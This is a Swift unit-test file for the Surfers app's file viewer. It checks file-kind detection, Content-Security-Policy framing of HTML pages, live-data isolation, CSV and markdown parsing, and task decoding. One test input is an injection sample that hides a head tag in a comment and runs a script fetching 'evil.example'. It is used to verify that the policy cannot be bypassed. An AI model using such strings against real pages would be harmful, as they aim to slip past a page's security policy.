import XCTest
@testable import Surfers

/// The phone must pick the same viewer as the Mac (app/src/shared/file-kinds.ts) and read files the same way.
final class FileViewerTests: XCTestCase {
    func testPicksTheSameViewerAsTheMac() {
        XCTAssertEqual(FileKind(name: "applications/00_CHECKLIST.md"), .markdown)
        XCTAssertEqual(FileKind(name: "jobs.CSV"), .csv)
        XCTAssertEqual(FileKind(name: "profile.json"), .json)
        XCTAssertEqual(FileKind(name: "score.py"), .code)
        XCTAssertEqual(FileKind(name: "Dockerfile"), .code)
        XCTAssertEqual(FileKind(name: "notes.txt"), .text)
        XCTAssertEqual(FileKind(name: "shot.webp"), .image)
        XCTAssertEqual(FileKind(name: "letter.pdf"), .pdf)
        XCTAssertEqual(FileKind(name: "portfolio.zip"), .external)
        XCTAssertEqual(FileKind(name: "budget.xlsx"), .external)
        XCTAssertEqual(FileKind(name: "LICENSE"), .text)
        XCTAssertEqual(FileKind(name: "mocks/routing.html"), .html)
        XCTAssertTrue(FileKind.html.isText)
    }

    /// The same placement rules as the Mac's framedPage (app/test/artifacts.test.ts).
    func testFramesPagesLikeTheMac() {
        let policy = "<meta http-equiv=\"Content-Security-Policy\""
        // The policy comes first, after a doctype the page opens with and nothing else: never where the page says its head is.
        XCTAssertTrue(PageFrame.framed("<!doctype html><html lang=\"en\"><head><title>x</title></head></html>").hasPrefix("<!doctype html>" + policy))
        XCTAssertTrue(PageFrame.framed("<html><body>x</body></html>").hasPrefix(policy), "a whole page without a doctype gets none")
        XCTAssertTrue(PageFrame.framed("  <HEAD><title>x</title></HEAD>").hasPrefix(policy))
        // A comment that looks like a head: the policy used to go inside it, where it did nothing.
        for trick in ["<!--<head>--><script>fetch('https://evil.example')</script>", "<!-- <html> --><p>x</p>", "<!--<!doctype html>--><p>x</p>"] {
            let page = PageFrame.framed(trick)
            XCTAssertTrue(page.hasPrefix("<!doctype html><meta charset=\"utf-8\">" + policy), trick)
            XCTAssertLessThan(page.range(of: policy)!.lowerBound, page.range(of: "<!--")!.lowerBound, trick)
        }
        let commented = PageFrame.framed("<!doctype html><!--<head>--><p>x</p>")
        XCTAssertTrue(commented.hasPrefix("<!doctype html>" + policy))
        XCTAssertTrue(PageFrame.framed("<!DOCTYPE html>\n<p>x</p>").hasPrefix("<!DOCTYPE html>" + policy))
        XCTAssertTrue(PageFrame.framed("<div>x</div>").hasPrefix("<!doctype html><meta charset=\"utf-8\">" + policy))
        let header = PageFrame.framed("<!doctype html><header>x</header>")
        XCTAssertLessThan(header.range(of: policy)!.lowerBound, header.range(of: "<header>")!.lowerBound)
        XCTAssertTrue(PageFrame.framed("<div>x</div>").contains("name=\"viewport\""))
        XCTAssertFalse(PageFrame.framed("<head><meta name=\"viewport\" content=\"width=400\"></head>").contains("initial-scale=1"))
        XCTAssertTrue(PageFrame.policy.contains("connect-src https:"))
    }

    /// A page has its crew's live data or the open web, never both. The same spellings as the Mac's test (app/test/frame-server.test.ts).
    func testAPageWithLiveDataGetsNothingElseFromTheWeb() {
        for html in ["surfers.data.get()", "window.surfers?.data.onChange(draw)", "surfers['data']", "const S = window.surfers;",
                     "const { data } = window.surfers", "if (window.surfers) start(window.surfers)", "self['surfers'].x"] {
            XCTAssertTrue(PageFrame.readsLiveData(html), html)
            XCTAssertTrue(PageFrame.framed(html).contains(PageFrame.livePolicy), html)
            XCTAssertTrue(PageFrame.framed(html).contains("RTCPeerConnection"), html)
        }
        for html in ["<h1>Surfers</h1> heysurfers.com", "window.surfers.prompt(\"Go\")", "surfers.prompt(\"Go\")", "window.surfers.onStatus(f)"] {
            XCTAssertFalse(PageFrame.readsLiveData(html), html)
            XCTAssertTrue(PageFrame.framed(html).contains(PageFrame.policy), html)
        }
        let rules = Dictionary(uniqueKeysWithValues: PageFrame.livePolicy.components(separatedBy: "; ").map { ($0.components(separatedBy: " ")[0], $0) })
        XCTAssertEqual(rules["connect-src"], "connect-src 'none'")
        XCTAssertEqual(rules["img-src"], "img-src data: blob:")
        XCTAssertEqual(rules["media-src"], "media-src data: blob:")
        for name in ["script-src", "style-src", "font-src"] { XCTAssertFalse((rules[name] ?? "https: ").contains("https: "), name) }
    }

    /// A page's message and links take a press of yours, and one press is one message.
    func testAPageAsksOnlyAfterAPress() {
        var press = PagePress()
        let t = Date(timeIntervalSince1970: 1_800_000_000)
        XCTAssertFalse(press.counts(t))
        XCTAssertEqual(press.send(t), PagePress.needed)
        press.note(t)
        XCTAssertTrue(press.counts(t + 4))
        XCTAssertNil(press.send(t + 0.1))
        XCTAssertNotNil(press.send(t + 0.2), "a second message from the same press")
        XCTAssertNil(press.send(t + 2))
        XCTAssertFalse(press.counts(t + 6))
        XCTAssertEqual(press.send(t + 6), PagePress.needed)
    }

    func testReadsCSVLikeTheMac() {
        XCTAssertEqual(FileFormat.delimited("a,b\n\"x, y\",\"say \"\"hi\"\"\"\r\n\"two\nlines\",3\n", separator: ","), [
            ["a", "b"], ["x, y", "say \"hi\""], ["two\nlines", "3"],
        ])
        XCTAssertEqual(FileFormat.delimited("a\tb\n1\t2", separator: "\t"), [["a", "b"], ["1", "2"]])
    }

    func testReadsTheMacsColouredLines() {
        let runs = FileFormat.colourRuns("<span class=\"sx-kw\">def</span> <span class=\"sx-fn\">f</span>(): <span class=\"sx-str\">&quot;&lt;b&gt;&quot;</span>")
        XCTAssertEqual(runs.map(\.text), ["def", " ", "f", "(): ", "\"<b>\""])
        XCTAssertEqual(runs.map(\.kind), ["kw", nil, "fn", nil, "str"])
        XCTAssertEqual(FileFormat.colourRuns("plain &amp; simple").map(\.text), ["plain & simple"])
    }

    func testFollowsLinksBetweenTheTasksFiles() {
        XCTAssertEqual(FileFormat.relative("../jobs.csv", from: "applications/00_CHECKLIST.md"), "jobs.csv")
        XCTAssertEqual(FileFormat.relative("01_xero.md#why", from: "applications/00_CHECKLIST.md"), "applications/01_xero.md")
        XCTAssertEqual(FileFormat.relative("my%20notes.md", from: "a.md"), "my notes.md")
        XCTAssertNil(FileFormat.relative("https://example.com", from: "a.md"))
        XCTAssertNil(FileFormat.relative("#top", from: "a.md"))
    }

    @MainActor
    func testReadsMarkdownTablesAndCheckboxes() {
        XCTAssertEqual(DocumentText.tableRows("| File | What |\n|---|---|\n| a.md | Notes |"), [["File", "What"], ["a.md", "Notes"]])
        XCTAssertEqual(DocumentText.checkbox("[x] Done").0, true)
        XCTAssertEqual(DocumentText.checkbox("[ ] To do").1, "To do")
        XCTAssertNil(DocumentText.checkbox("Plain").0)
    }

    func testOnlyRepoTasksWithChangesGoToReview() throws {
        let json = #"{"id":"t","projectId":"p","title":"T","brief":"b","model":"m","effort":"medium","status":"ready","busy":false,"line":"","createdAt":1,"updatedAt":1,"worktrees":[],"report":{"files":[{"path":"a/results.md","size":3000}],"notes":1}}"#
        let t = try JSONDecoder().decode(AgentTask.self, from: Data(json.utf8))
        XCTAssertTrue(t.reviewsInThread)
        XCTAssertEqual(t.report?.files.first?.name, "results.md")
        XCTAssertEqual(t.report?.files.first?.folder, "a")
    }

    func testMockOnlyTaskReviewsInThread() throws {
        let json = #"{"id":"t","projectId":"p","title":"T","brief":"b","model":"m","effort":"medium","status":"ready","busy":false,"line":"","createdAt":1,"updatedAt":1,"worktrees":[{"path":"/r/.ao/worktrees/t"}],"hasChanges":false,"report":{"files":[{"path":"mock.html","size":3000}],"notes":0,"addedToRepo":1}}"#
        let t = try JSONDecoder().decode(AgentTask.self, from: Data(json.utf8))
        XCTAssertTrue(t.reviewsInThread)
        XCTAssertEqual(t.report?.addedToRepo, 1)
    }
}
